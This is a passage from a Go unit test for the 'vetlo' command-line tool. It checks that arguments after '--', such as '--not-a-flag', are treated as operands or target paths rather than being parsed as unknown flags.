		t.Fatalf("vetlo check <dir> -- --not-a-flag exited %d, want 2 (stderr=%q)", code, errOut.String())
	}
	stderr := errOut.String()
	if !strings.Contains(stderr, "unexpected extra arguments: [--not-a-flag]") {
		t.Errorf("expected only [--not-a-flag] as extra argument, got stderr=%q", stderr)
	}
	if strings.Contains(stderr, "flag provided but not defined") {
		t.Errorf("operand after -- was parsed as a flag: stderr=%q", stderr)
	}

	// `vetlo check --offline -- --not-a-flag` must treat `--not-a-flag` as target path, not an unknown flag.
	out.Reset()
	errOut.Reset()
	code = run([]string{"check", "--offline", "--", "--not-a-flag"}, &out, &errOut)
	if code != 2 {
		t.Fatalf("vetlo check --offline -- --not-a-flag exited %d, want 2 (stderr=%q)", code, errOut.String())
	}
	if strings.Contains(errOut.String(), "flag provided but not defined") {
		t.Errorf("target after -- was parsed as a flag: stderr=%q", errOut.String())
	}
}
